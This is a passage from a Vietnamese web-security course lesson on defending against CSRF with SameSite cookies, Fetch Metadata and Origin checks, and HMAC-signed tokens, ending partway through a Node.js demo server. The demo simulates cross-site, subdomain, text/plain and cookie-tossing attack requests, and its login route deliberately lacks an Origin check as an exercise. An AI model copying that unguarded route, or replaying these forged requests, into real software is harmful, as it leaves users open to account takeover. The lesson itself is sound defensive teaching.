  <li><strong>Điểm mù #2 — Subdomain anh em bị chiếm quyền hoặc dính XSS (<code>Same-Site ≠ Same-Origin</code>):</strong> Nhớ lại <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>: một <em>Site (trang chung gốc)</em> tính theo <code>scheme + eTLD+1</code> (<code>https://labflow.vn</code>). Vì thế trang blog sự kiện bỏ quên <code>https://promo.labflow.vn</code> và app chính <code>https://app.labflow.vn</code> là <strong>cùng site (same-site)</strong>! Nhìn Tình huống 6: form <code>POST</code> giả từ <code>promo.labflow.vn</code> bắn sang <code>app.labflow.vn</code> <strong>vượt qua cả <code>SameSite=Lax</code> LẪN <code>SameSite=Strict</code></strong>! Nhưng hãy nhìn header <code>Sec-Fetch-Site: same-site</code> (KHÔNG PHẢI <code>same-origin</code>!) — trình duyệt đã báo ngay cho server biết request này xuất phát từ subdomain khác!</li>
  <li><strong>Điểm mù #3 — Cửa sổ 2 phút <code>Lax+POST</code> của Chrome khi bỏ trống <code>SameSite</code>:</strong> Nhìn Tình huống 4! Nếu dev quên viết rõ <code>SameSite=Lax</code> trong <code>Set-Cookie</code> mà ỷ lại mặc định của Chrome, Chrome vẫn đính cookie mới tạo vào form <code>POST</code> liên trang cấp cao nhất trong suốt 120 giây đầu tiên (ngoại lệ tương thích cho các luồng đăng nhập SSO cũ). Chỉ cần ghi tường minh <code>SameSite=Lax</code> là khoá chết khe hở 2 phút này ngay lập tức.</li>
  <li><strong>Điểm mù #4 — Các luồng bắt buộc dùng <code>SameSite=None; Secure</code>:</strong> Widget nhúng liên trang, iframe bên thứ ba hay luồng callback <code>POST</code> thanh toán/OAuth dùng <code>SameSite=None; Secure</code> hoàn toàn không có lá chắn <code>SameSite</code>.</li>
  <li><strong>Điểm mù #5 — Khác biệt mặc định giữa trình duyệt, WebView cũ và chuyển hướng nội bộ:</strong> Nếu bỏ trống <code>SameSite</code>, <strong>Firefox và Safari không mặc định <code>SameSite=Lax</code></strong> (chỉ Chrome, Edge và trình duyệt nhân Chromium mới mặc định <code>Lax</code>), khiến người dùng Firefox/Safari vẫn hoàn toàn hở trước form <code>POST</code> liên trang. Ngoài ra trình duyệt/WebView nhúng quá cũ có thể không thực thi <code>SameSite</code> đồng nhất, và lỗi open redirect trên chính trang bạn có thể kết hợp với điều hướng cấp cao nhất. Vì vậy luôn ghi tường minh <code>SameSite=Lax</code> kết hợp kiểm tra phía server.</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-1-csrf-a2.webp" alt="So sánh giữa việc chỉ trông cậy vào SameSite=Lax khiến request từ subdomain cùng site và link GET đổi trạng thái vẫn lọt qua, với phòng thủ đa lớp kết hợp SameSite=Lax, kiểm tra Fetch Metadata cùng Origin và token CSRF gắn theo phiên."></p>
<p><em>Hình trên:</em> <code>SameSite=Lax</code> là cổng chặn vòng ngoài cực kỳ giá trị giúp dẹp phần lớn form <code>POST</code> liên trang, nhưng request từ subdomain anh em và link <code>GET</code> đổi dữ liệu vẫn lách qua được. Phòng thủ đa lớp thực thụ chồng 3 chốt bảo vệ ăn khớp nhau để không khe hở đơn lẻ nào phá được server.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "<code>SameSite=Lax</code> (hoặc <code>SameSite=Strict</code>) đã diệt sạch CSRF rồi, xoá bỏ CSRF token cho gọn!"</strong> Sai hoàn toàn. <code>SameSite=Lax</code> là <em>lớp khiên đầu tiên</em> tuyệt vời, không phải lá chắn duy nhất. Một subdomain bỏ quên bị XSS (<code>promo.labflow.vn</code> → <code>app.labflow.vn</code>) vượt qua cả <code>SameSite=Lax</code> lẫn <code>SameSite=Strict</code>, còn một route lỡ đổi dữ liệu bằng <code>GET</code> cũng lách qua <code>SameSite=Lax</code> ngon lành. Luôn ghép <code>SameSite=Lax</code> tường minh với kiểm tra <code>Sec-Fetch-Site</code>/<code>Origin</code> và token CSRF phía server.</p></div>

<h3>Phòng thủ đa lớp: Synchronizer Token, Signed Double-Submit Cookie và Fetch Metadata</h3>
<p>Bây giờ hãy dựng bộ giáp chống CSRF 4 tầng theo đúng khuyến nghị của OWASP CSRF Prevention Cheat Sheet. Mỗi tầng rất gọn nhẹ, chạy nhanh và bịt đúng điểm mù của tầng kia:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Cookie &amp; ngữ nghĩa HTTP</span><span class="lz-v">Khai báo rõ <code>__Host-sid=...; Path=/; HttpOnly; Secure; SameSite=Lax</code> (không bao giờ bỏ trống <code>SameSite</code>), không đổi dữ liệu trên <code>GET</code>/<code>HEAD</code>/<code>OPTIONS</code>, và ép chặt <code>Content-Type: application/json</code> trên API JSON.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Fetch Metadata &amp; Origin</span><span class="lz-v">Kiểm tra các <strong>forbidden header (header cấm JS giả mạo)</strong> do trình duyệt tự gắn trên mọi thao tác ghi: theo mặc định chặt cùng origin (UI và API chung một origin), chặn ngay nếu <code>Sec-Fetch-Site</code> khác <code>same-origin</code> (hoặc <code>none</code>) và so khớp chính xác <code>Origin</code> (hoặc origin tách từ <code>Referer</code>) với danh sách trắng (<code>https://app.labflow.vn</code>). Nếu SPA tách origin gọi <code>api.labflow.vn</code>, chỉ cho <code>same-site</code> khi <code>Origin</code> nằm trong allowlist và vẫn bắt buộc token CSRF.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Token CSRF không đoán được</span><span class="lz-v">Dùng <strong>Synchronizer Token Pattern (mẫu token đồng bộ)</strong> lưu token ngẫu nhiên 256-bit trong phiên phía server cho app có trạng thái, HOẶC <strong>Signed Double-Submit Cookie (cookie gửi kép có ký HMAC)</strong> gắn <code>__Host-</code> cho SPA/API phi trạng thái. Luôn so sánh bằng <code>crypto.timingSafeEqual</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Kiểm soát XSS (Chương 2)</span><span class="lz-v">Mọi lớp chống CSRF đều giả định không có JS độc chạy ngay trên origin của bạn. Giữ vững cơ chế escape của React, làm sạch HTML (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>) và CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</span></div>
</div>

<div class="callout warn"><strong>Lưu ý kiến trúc quan trọng — SPA ở <code>app.labflow.vn</code> gọi API tách riêng ở <code>api.labflow.vn</code>:</strong> Nhớ lại <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>: <code>https://app.labflow.vn</code> và <code>https://api.labflow.vn</code> là <strong>same-site nhưng KHÁC origin</strong>! Do đó, quy tắc chặn mọi <code>Sec-Fetch-Site !== 'same-origin'</code> (như Demo 3 và middleware Express bên dưới) là <strong>mặc định chặt áp dụng khi giao diện và API dùng chung một origin</strong> (ví dụ đi qua cùng một reverse proxy hoặc BFF tại <code>https://app.labflow.vn</code>). Nếu bạn tách frontend ở <code>app.labflow.vn</code> và API ở <code>api.labflow.vn</code>, trình duyệt sẽ gửi <code>Sec-Fetch-Site: same-site</code> kèm <code>Origin: https://app.labflow.vn</code> — khi đó hãy chặn ngay <code>cross-site</code>, cho phép <code>same-site</code> <strong>chỉ khi <code>Origin</code> nằm chính xác trong allowlist</strong> (chặn mọi subdomain lạ như <code>promo.labflow.vn</code>), cấu hình CORS chặt (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Bài 5.2</a>), và <strong>vẫn bắt buộc kiểm token CSRF</strong>!</div>

<p><strong>Vì sao header <code>Origin</code> khác nhau giữa <code>fetch()</code> cùng origin và khác origin — và vì sao kẻ xấu không tự sửa được?</strong> Trình duyệt tự tính giá trị <code>Origin</code> (<code>scheme + host + port</code>) và xếp nó vào nhóm <em>forbidden header</em> mà mã JS trên trang không thể ghi đè. Khi chính app của bạn trên <code>https://app.labflow.vn</code> gọi <code>fetch('/api/account/email', { method: 'POST', ... })</code>, trình duyệt tự gắn <code>Origin: https://app.labflow.vn</code> và <code>Sec-Fetch-Site: same-origin</code> (lưu ý: với <code>GET</code>/<code>HEAD</code> cùng origin, trình duyệt thường bỏ qua <code>Origin</code> — không sao vì phương thức đọc không được phép đổi dữ liệu). Ngược lại, khi script hoặc form trên <code>https://evil-promo.example</code> gọi sang API của bạn, trình duyệt gắn <code>Origin: https://evil-promo.example</code> cùng <code>Sec-Fetch-Site: cross-site</code>; subdomain anh em như <code>https://promo.labflow.vn</code> nhận <code>Origin: https://promo.labflow.vn</code> cùng <code>Sec-Fetch-Site: same-site</code>; còn <code>&lt;iframe&gt;</code> sandbox hoặc trang <code>data:</code> gửi <code>Origin: null</code>. Bên trong trình duyệt nạn nhân, JS của kẻ xấu không thể giả mạo <code>Origin</code> — còn trên máy của bạn, <code>curl</code> không phải trình duyệt nên bạn có thể truyền tuỳ ý <code>-H 'Origin: ...'</code> để tự kiểm tra xem server có chặn đúng 403 không!</p>

<p><strong>Hai mẫu token CSRF chạy bên trong ra sao?</strong> Theo dõi từng bước của cả hai cơ chế:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Mẫu A</span><span class="lz-t">Synchronizer Token (Có trạng thái)</span><span class="lz-d">Lúc đăng nhập, server sinh <code>csrfToken</code> ngẫu nhiên 256-bit và lưu vào phiên của user trong Redis/DB. Giao diện gửi kèm nó qua ô form ẩn hoặc header <code>X-CSRF-Token</code>. Server so khớp token nhận được với token lưu trong phiên bằng <code>timingSafeEqual</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Vì sao chặn được?</span><span class="lz-t">Same-Origin Policy cấm đọc trộm</span><span class="lz-d"><code>evil-promo.example</code> (và cả <code>promo.labflow.vn</code>) gửi form giả sang được, nhưng chính sách cùng nguồn gốc (SOP) cấm tuyệt đối chúng đọc HTML hay JSON trả về từ LabFlow để lấy token bí mật.</span></div>
  <div class="lz-step"><span class="lz-k">Mẫu B</span><span class="lz-t">Signed Double-Submit Cookie (Phi trạng thái)</span><span class="lz-d">Server tính <code>token = nonce + "." + HMAC(secret, sidHash + "!" + nonce)</code>, đặt vào cookie <strong>không có HttpOnly</strong> mang tên <code>__Host-csrf</code>; JS của SPA đọc cookie đó rồi chép vào header <code>X-CSRF-Token</code>. Server kiểm CẢ HAI: <code>cookie === header</code> VÀ chữ ký HMAC hợp lệ!</span></div>
  <div class="lz-step"><span class="lz-k">Vì sao phải ký HMAC?</span><span class="lz-t">Chặn Cookie Tossing từ subdomain</span><span class="lz-d">Nếu không có chữ ký HMAC và tiền tố <code>__Host-</code>, kẻ xấu đứng trên <code>promo.labflow.vn</code> có thể cấy cookie giả <code>csrf=evil123; Domain=labflow.vn</code> rồi gửi luôn header <code>X-CSRF-Token: evil123</code> (vượt qua Double-Submit ngây thơ!). Ký HMAC bằng khoá bí mật server gắn với phiên khiến kẻ xấu không thể tự tạo chữ ký.</span></div>
</div>

<p><strong>Vì sao <code>__Host-csrf</code> cố ý KHÔNG đặt <code>HttpOnly</code> trong khi <code>__Host-sid</code> LUÔN PHẢI có <code>HttpOnly</code>?</strong> Nghĩ chậm một nhịp: ở chế độ Double-Submit Cookie, chính JavaScript frontend của bạn chạy trên <code>https://app.labflow.vn</code> <em>cần</em> đọc giá trị của <code>__Host-csrf</code> để gắn vào header <code>X-CSRF-Token</code>. Cho phép JS cùng origin đọc <code>__Host-csrf</code> không hề làm yếu khả năng chống CSRF vì trang khác origin vẫn bị Same-Origin Policy chặn không đọc được và không ký giả được HMAC. Còn cookie phiên thật <code>__Host-sid</code> vẫn giữ chặt <code>HttpOnly</code> để JS không bao giờ đọc trộm được qua <code>document.cookie</code>.</p>

<p><strong>Frontend React/SPA lấy <code>csrfToken</code> của Synchronizer Token bằng cách nào và gắn vào <code>fetch()</code> ra sao?</strong> Khi đăng nhập, backend trả về <code>csrfToken</code> ngay trong JSON response của <code>POST /auth/login</code> (như Demo 3 bên dưới), và SPA giữ nó trong <strong>bộ nhớ JS (RAM)</strong> — không lưu vào <code>localStorage</code>. Mỗi khi người dùng tải lại trang (F5 làm mất biến RAM trong khi cookie phiên <code>HttpOnly</code> vẫn còn), SPA gọi một endpoint cùng origin nhẹ như <code>GET /api/csrf-token</code> để lấy lại token gắn với phiên hiện tại, rồi đính vào header <code>X-CSRF-Token</code> trên mọi lệnh <code>fetch()</code> ghi dữ liệu (đoạn mã client minh hoạ — không chạy trong Node):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Phía client SPA (React/JS) — cách frontend lấy và gửi kèm CSRF token</span>
<span class="tok-comment">// 1. Lấy csrfToken từ response đăng nhập, hoặc gọi GET /api/csrf-token sau khi tải lại trang</span>
async function loadCsrfToken() {
  const r = await fetch('/api/csrf-token', { credentials: 'include' });
  const { csrfToken } = await r.json();
  return csrfToken; <span class="tok-comment">// giữ trong RAM (biến JS), tuyệt đối không lưu localStorage</span>
}

<span class="tok-comment">// 2. Gắn token vào header X-CSRF-Token trên mọi thao tác ghi</span>
const token = await loadCsrfToken();
const res = await fetch('/api/account/email', {
  method: 'POST',
  credentials: 'include',
  headers: {
    'X-CSRF-Token': token,
    'Content-Type': 'application/json',
  },
  body: JSON.stringify({ newEmail: 'an.new@fpt.edu.vn' }),
});</code></pre>
<p>Tuỳ chọn <code>credentials: 'include'</code> buộc trình duyệt gửi kèm cookie phiên <code>__Host-sid</code> dạng <code>HttpOnly</code> (bắt buộc nếu API ở origin khác và dùng an toàn cả khi cùng origin). Trang của kẻ xấu không thể đọc kết quả từ <code>GET /api/csrf-token</code> (do Same-Origin Policy) và không thể tự ý gửi header tuỳ biến <code>X-CSRF-Token</code> liên trang nếu không vượt qua kiểm tra CORS preflight chặt chẽ.</p>

<table>
  <thead>
    <tr>
      <th>Cơ chế phòng thủ</th>
      <th>Hợp nhất với hệ thống nào?</th>
      <th>Cần kho lưu phiên trên server?</th>
      <th>Chặn được CSRF từ subdomain anh em?</th>
      <th>Điểm cần lưu ý</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Synchronizer Token Pattern</strong> (Token đồng bộ)</td>
      <td>Web render phía server (EJS/Thymeleaf) &amp; app Express/Spring có session</td>
      <td>Có (Redis / PostgreSQL)</td>
      <td><strong>Có</strong> (gắn chặt vào đúng phiên)</td>
      <td>Xoay token mới lúc đăng nhập để chống cố định token trước đăng nhập</td>
    </tr>
    <tr>
      <td><strong>Signed Double-Submit Cookie</strong> (HMAC + <code>__Host-</code>)</td>
      <td>SPA + API phi trạng thái có dùng cookie xác thực <code>HttpOnly</code></td>
      <td>Không (chỉ cần khoá bí mật HMAC trên server)</td>
      <td><strong>Có</strong> (HMAC + <code>__Host-</code> diệt trò cookie tossing)</td>
      <td>Bản Double-Submit <em>không ký</em> rất dễ bị subdomain vượt qua</td>
    </tr>
    <tr>
      <td><strong>Fetch Metadata (<code>Sec-Fetch-Site</code>) + <code>Origin</code></strong></td>
      <td>Mọi web app &amp; API hiện đại làm lớp middleware nhanh</td>
      <td>Không</td>
      <td><strong>Có</strong> (mặc định chặt chặn <code>same-site</code>; kiến trúc tách origin kiểm allowlist <code>Origin</code>)</td>
      <td>Với SPA→API tách origin (<code>same-site</code>), kiểm allowlist <code>Origin</code> chính xác + giữ token CSRF</td>
    </tr>
    <tr>
      <td><strong>Chỉ dùng header <code>Authorization: Bearer</code></strong> (token giữ trong RAM, KHÔNG dùng cookie)</td>
      <td>REST API thuần phi trạng thái &amp; ứng dụng di động</td>
      <td>Không</td>
      <td><strong>Có</strong> (trình duyệt không tự gắn header tuỳ biến)</td>
      <td>Nhớ <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3</a>: nếu <code>/auth/refresh</code> hay <code>/auth/logout</code> đọc cookie <code>HttpOnly</code>, <em>đúng các route đó</em> vẫn phải có lớp chống CSRF!</td>
    </tr>
  </tbody>
</table>

<div class="note-ct"><strong>Bài học thật từ một dự án sinh viên đang chạy production (15/11/2026):</strong> khi rà soát bảo mật một bộ định tuyến xác thực Express, nhóm phát hiện route <code>/role</code> đang so sánh một header bí mật nội bộ (<code>X-Internal-Token</code>) bằng toán tử <code>===</code> thường của JavaScript. Phép <code>===</code> dừng ngay ở ký tự đầu tiên khác nhau, làm rò dần bí mật qua sai lệch thời gian phản hồi (timing side channel). Bản vá đã đổi sang dùng hàm <strong>so sánh hằng thời gian (constant-time comparison)</strong> <code>crypto.timingSafeEqual</code> (kiểm tra bằng nhau về độ dài byte trước). Hãy giữ đúng thói quen này mỗi khi đối chiếu CSRF token hay chữ ký HMAC trên backend của bạn!</div>

<p>Giờ hãy chạy Demo 3 (<code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code>) để nhìn backend LabFlow đã vá chặn đứng toàn bộ đòn tấn công — <code>POST</code> liên trang, subdomain dính XSS, <code>text/plain</code> giả JSON, <code>GET</code> huỷ lịch, lấy nhầm token của user khác và trò cookie-tossing không chữ ký — trong khi request hợp lệ cùng origin đi qua êm ru:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</span>
<span class="tok-comment">// Chạy cục bộ: node chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</span>
<span class="tok-comment">// Backend LabFlow đã vá: SameSite=Lax + __Host- + Fetch Metadata/Origin + Synchronizer Token + Signed Double-Submit Cookie.</span>

import crypto from 'node:crypto';
import { pathToFileURL } from 'node:url';

function safeEqualText(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  const bufA = Buffer.from(a, 'utf8');
  const bufB = Buffer.from(b, 'utf8');
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

function parseCookies(cookieHeader = '') {
  const out = {};
  for (const part of cookieHeader.split(';')) {
    const idx = part.indexOf('=');
    if (idx === -1) continue;
    const k = part.slice(0, idx).trim();
    const v = part.slice(idx + 1).trim();
    if (k) out[k] = v;
  }
  return out;
}

export function createHardenedLabFlowApp({
  hmacSecret = crypto.randomBytes(32).toString('hex'),
  allowedOrigin = 'https://app.labflow.vn',
} = {}) {
  const users = {
    an_sv: { email: 'an.sv@fpt.edu.vn', points: 100 },
    binh_sv: { email: 'binh.sv@fpt.edu.vn', points: 100 },
    hacker_sv: { email: 'hacker@evil-promo.example', points: 0 },
  };
  const bookings = new Map([
    ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
  ]);
  const sessions = new Map(); <span class="tok-comment">// sidHash -&gt; { user, csrfToken, sidHash }</span>

  const sha256 = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex');

  function signDoubleSubmitToken(sidHash) {
    const nonce = crypto.randomBytes(16).toString('base64url');
    const sig = crypto
      .createHmac('sha256', hmacSecret)
      .update(&#96;&#36;{sidHash}!&#36;{nonce}&#96;)
      .digest('base64url');
    return &#96;&#36;{nonce}.&#36;{sig}&#96;;
  }

  function verifyDoubleSubmitToken(sidHash, token) {
    if (typeof token !== 'string') return false;
    const parts = token.split('.');
    if (parts.length !== 2) return false;
    const [nonce, sig] = parts;
    if (!nonce || !sig) return false;
    const expectedSig = crypto
      .createHmac('sha256', hmacSecret)
      .update(&#96;&#36;{sidHash}!&#36;{nonce}&#96;)
      .digest('base64url');
    return safeEqualText(sig, expectedSig);
  }

  <span class="tok-comment">// Lớp 2: Kiểm Fetch Metadata (Sec-Fetch-Site) + Origin khớp chính xác.</span>
  <span class="tok-comment">// Mặc định chặt cho kiến trúc UI và API cùng origin (app.labflow.vn). Nếu SPA tách origin</span>
  <span class="tok-comment">// gọi api.labflow.vn, cho phép 'same-site' CHỈ KHI Origin nằm trong allowlist và vẫn bắt buộc token CSRF.</span>
  function checkOriginAndFetchMetadata(headers) {
    const secFetchSite = (headers['sec-fetch-site'] || '').toLowerCase();
    if (secFetchSite &amp;&amp; secFetchSite !== 'same-origin' &amp;&amp; secFetchSite !== 'none') {
      return { ok: false, reason: &#96;Chan boi Sec-Fetch-Site=&#36;{secFetchSite}&#96; };
    }

    const origin = headers.origin;
    if (origin) {
      if (origin !== allowedOrigin) {
        return { ok: false, reason: &#96;Origin khong khop (&#36;{origin})&#96; };
      }
      return { ok: true };
    }

    const referer = headers.referer;
    if (referer) {
      try {
        if (new URL(referer).origin === allowedOrigin) return { ok: true };
      } catch {
        <span class="tok-comment">// Referer hỏng</span>
      }
      return { ok: false, reason: 'Referer khong khop allowedOrigin' };
    }

    return { ok: false, reason: 'Thieu ca Origin va Referer cho thao tac ghi' };
  }

  function handleRequest({ method, path, headers = {}, rawBody = '' }) {
    const parsed = new URL(path, allowedOrigin);
    const normHeaders = {};
    for (const [k, v] of Object.entries(headers)) normHeaders[k.toLowerCase()] = v;

    <span class="tok-comment">// 1. Đăng nhập: cấp __Host-sid (SameSite=Lax) + Synchronizer Token + Signed Double-Submit Cookie</span>
    <span class="tok-comment">// TODO (Thực hành bước 2): nhánh này cố ý chưa kiểm Origin/Sec-Fetch-Site — hãy chặn Login CSRF tại đây!</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/auth/login') {
      const data = JSON.parse(rawBody || '{}');
      if (!users[data.username]) {
        return { status: 401, headers: {}, body: { error: 'Sai tai khoan' } };
      }
      const rawSid = crypto.randomBytes(32).toString('base64url');
      const sidHash = sha256(rawSid);
      const syncCsrfToken = crypto.randomBytes(32).toString('base64url');
      sessions.set(sidHash, { user: data.username, csrfToken: syncCsrfToken, sidHash });

      const signedCookieToken = signDoubleSubmitToken(sidHash);
      return {
        status: 200,
        headers: {
          'Set-Cookie': [
            &#96;__Host-sid=&#36;{rawSid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800&#96;,
            &#96;__Host-csrf=&#36;{signedCookieToken}; Path=/; Secure; SameSite=Lax; Max-Age=28800&#96;,
          ],
        },
        body: { ok: true, user: data.username, csrfToken: syncCsrfToken, signedCookieToken },
      };
    }

    <span class="tok-comment">// 2. Nạp phiên từ __Host-sid</span>
    const cookies = parseCookies(normHeaders.cookie);
    const rawSid = cookies['__Host-sid'];
    const session = rawSid ? sessions.get(sha256(rawSid)) : null;
    if (!session) {
      return { status: 401, headers: {}, body: { error: 'Chua dang nhap' } };
    }

    <span class="tok-comment">// 3. Cấm đổi trạng thái qua GET</span>
    if (method === 'GET' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
      return { status: 405, headers: { Allow: 'POST' }, body: { error: 'Phai dung POST de huy lich' } };
    }

    <span class="tok-comment">// 4. Với mọi thao tác ghi: bắt buộc kiểm Origin/Sec-Fetch-Site + Content-Type + CSRF token</span>
    const isMutating = ['POST', 'PUT', 'PATCH', 'DELETE'].includes(method);
    if (isMutating) {
      const originCheck = checkOriginAndFetchMetadata(normHeaders);
      if (!originCheck.ok) {
        return { status: 403, headers: {}, body: { error: 'CSRF_BLOCKED_ORIGIN', detail: originCheck.reason } };
      }

      const contentType = (normHeaders['content-type'] || '').split(';')[0].trim().toLowerCase();
      if (contentType !== 'application/json') {
        return { status: 415, headers: {}, body: { error: 'Chi chap nhan Content-Type: application/json' } };
      }
    }

    <span class="tok-comment">// 5a. Endpoint dùng Synchronizer Token Pattern (so khớp hằng thời gian với token gắn phiên)</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/account/email') {
      const sentToken = normHeaders['x-csrf-token'] || '';
      if (!safeEqualText(sentToken, session.csrfToken)) {
        return { status: 403, headers: {}, body: { error: 'CSRF_TOKEN_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      users[session.user].email = data.newEmail;
      return { status: 200, headers: {}, body: { ok: true, user: session.user, newEmail: data.newEmail } };
    }

    <span class="tok-comment">// 5b. Endpoint hủy lịch dùng POST + Synchronizer Token</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/bookings/cancel') {
      const sentToken = normHeaders['x-csrf-token'] || '';
      if (!safeEqualText(sentToken, session.csrfToken)) {
        return { status: 403, headers: {}, body: { error: 'CSRF_TOKEN_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      const booking = bookings.get(String(data.id));
      if (!booking || booking.owner !== session.user) {
        return { status: 404, headers: {}, body: { error: 'Khong tim thay lich' } };
      }
      booking.status = 'CANCELLED';
      return { status: 200, headers: {}, body: { ok: true, bookingId: booking.id, status: booking.status } };
    }

    <span class="tok-comment">// 5c. Endpoint dùng Signed Double-Submit Cookie Pattern (kiểm cookie === header VÀ chữ ký HMAC)</span>
    if (method === 'POST' &amp;&amp; parsed.pathname === '/api/transfer-points') {
      const cookieToken = cookies['__Host-csrf'] || '';
      const headerToken = normHeaders['x-csrf-token'] || '';
      const matchesBoth = safeEqualText(cookieToken, headerToken);
      const validSignature = verifyDoubleSubmitToken(session.sidHash, cookieToken);
      if (!matchesBoth || !validSignature) {
        return { status: 403, headers: {}, body: { error: 'CSRF_DOUBLE_SUBMIT_INVALID' } };
      }
      const data = JSON.parse(rawBody || '{}');
      const amount = Number(data.points);
      users[session.user].points -= amount;
      users[data.to].points += amount;
      return { status: 200, headers: {}, body: { ok: true, from: session.user, to: data.to, transferred: amount } };
    }

    return { status: 404, headers: {}, body: { error: 'Not found' } };
  }

  return { handleRequest, getState: () =&gt; ({ users, bookings }) };
}

<span class="tok-comment">// Chỉ chạy phần minh hoạ khi gọi trực tiếp tệp này (bỏ qua lúc tệp test import)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const app = createHardenedLabFlowApp();
  const loginAn = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username: 'an_sv' }),
  });
  const loginBinh = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username: 'binh_sv' }),
  });

  const sidAn = loginAn.headers['Set-Cookie'][0].split(';')[0];
  const csrfCookieAn = loginAn.headers['Set-Cookie'][1].split(';')[0];
  console.log('=== 1. SET-COOKIE AN TOAN SAU KHI DANG NHAP ===');
  console.log('Cookie phien:', loginAn.headers['Set-Cookie'][0].replace(/__Host-sid=[^;]+/, '__Host-sid=&lt;256bit&gt;'));
  console.log('Cookie CSRF :', loginAn.headers['Set-Cookie'][1].replace(/__Host-csrf=[^;]+/, '__Host-csrf=&lt;nonce.hmac&gt;'));

  console.log('&#92;n=== 2. CHAN FORM DOC CROSS-SITE VA SUBDOMAIN BI XSS ===');
  const rCross = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://evil-promo.example',
      'sec-fetch-site': 'cross-site',
      'content-type': 'application/json',
      'x-csrf-token': 'doan-bua',
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@evil-promo.example' }),
  });
  console.log('Cross-site POST  =&gt; HTTP', rCross.status, JSON.stringify(rCross.body));

  const rSubdomain = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://promo.labflow.vn',
      'sec-fetch-site': 'same-site',
      'content-type': 'application/json',
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@promo.labflow.vn' }),
  });
  console.log('Subdomain XSS    =&gt; HTTP', rSubdomain.status, JSON.stringify(rSubdomain.body));

  console.log('&#92;n=== 3. CHAN TEXT/PLAIN, CHAN GET HUY LICH VA CHAN DUNG NHAM TOKEN NGUOI KHAC ===');
  const rTextPlain = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'text/plain',
      'x-csrf-token': loginAn.body.csrfToken,
    },
    rawBody: '{"newEmail":"hacker@evil-promo.example","pad":"="}',
  });
  console.log('Form text/plain  =&gt; HTTP', rTextPlain.status, JSON.stringify(rTextPlain.body));

  const rGetCancel = app.handleRequest({
    method: 'GET',
    path: '/api/bookings/cancel?id=42',
    headers: { cookie: sidAn },
  });
  console.log('GET huy lich     =&gt; HTTP', rGetCancel.status, JSON.stringify(rGetCancel.body));

  const rWrongUserToken = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginBinh.body.csrfToken,
    },
    rawBody: JSON.stringify({ newEmail: 'stolen@evil.example' }),
  });
  console.log('Token cua binh_sv =&gt; HTTP', rWrongUserToken.status, JSON.stringify(rWrongUserToken.body));

  console.log('&#92;n=== 4. CHAN COOKIE-TOSSING TREN SIGNED DOUBLE-SUBMIT COOKIE ===');
  const rTossed = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{sidAn}; __Host-csrf=fakeNonce.fakeSig&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': 'fakeNonce.fakeSig',
    },
    rawBody: JSON.stringify({ to: 'hacker_sv', points: 50 }),
  });
  console.log('Cookie gia khop header nhung sai HMAC =&gt; HTTP', rTossed.status, JSON.stringify(rTossed.body));

  console.log('&#92;n=== 5. REQUEST HOP LE DI QUA CA HAI CO CHE ===');
  const rOkSync = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: sidAn,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': loginAn.body.csrfToken,
    },
    rawBody: JSON.stringify({ newEmail: 'an.new@fpt.edu.vn' }),
  });
  console.log('Synchronizer Token hop le        =&gt; HTTP', rOkSync.status, JSON.stringify(rOkSync.body));

  const rOkDouble = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
